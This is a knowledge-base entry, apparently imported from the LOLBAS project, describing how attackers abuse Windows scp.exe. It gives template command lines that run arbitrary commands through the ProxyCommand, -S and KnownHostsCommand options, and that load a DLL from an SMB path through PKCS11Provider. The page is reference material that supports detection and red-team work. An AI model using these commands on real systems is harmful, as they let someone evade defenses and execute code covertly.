---
title: "scp.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, execute]
---
# scp.exe

Used for uploading or downloading files over SSH.

## How attackers use it
- **Execute** (T1202): Spawns specified command from `scp.exe` -> `ssh.exe`, even if no SSH server is running on localhost (or any other address specified).
  `scp.exe -o ProxyCommand="{CMD}" . localhost:.`
- **Execute** (T1202): Spawns specified command from `scp.exe` -> `ssh.exe`, even if no SSH server is running on localhost (or any other address specified).
  `scp.exe -S "{CMD}" . localhost:.`
- **Execute** (T1218): Loads a DLL from an absolute path or SMB path into child process `ssh.exe` by abusing the `PKCS11Provider` option. The payload executes upon DLL load (`DllMain`) and requires exporting `C_GetFunctionList` to prevent premature termination by `scp.exe`.
  `scp -o PKCS11Provider="{PATH_SMB:.dll}" . win@github.com:.`
- **Execute** (T1202): Executes a local command through the `KnownHostsCommand` option. `scp.exe` forwards `-o` options to its child `ssh.exe` process, which invokes KnownHostsCommand to retrieve host keys during key exchange prior to user authentication. Does not require `PermitLocalCommand` and executes before authentication completes. Note that `scp.exe` converts single backslashes to forward slashes when passing `-o` values to `ssh.exe`, so the path argument in `KnownHostsCommand` must use double backslashes (`\\`).
  `scp.exe -o "StrictHostKeyChecking=no" -o "KnownHostsCommand=C:\\Windows\\System32\\cmd.exe /c {CMD}" . win@github.com:.`

## Normal locations
- `C:\Windows\System32\OpenSSH\scp.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
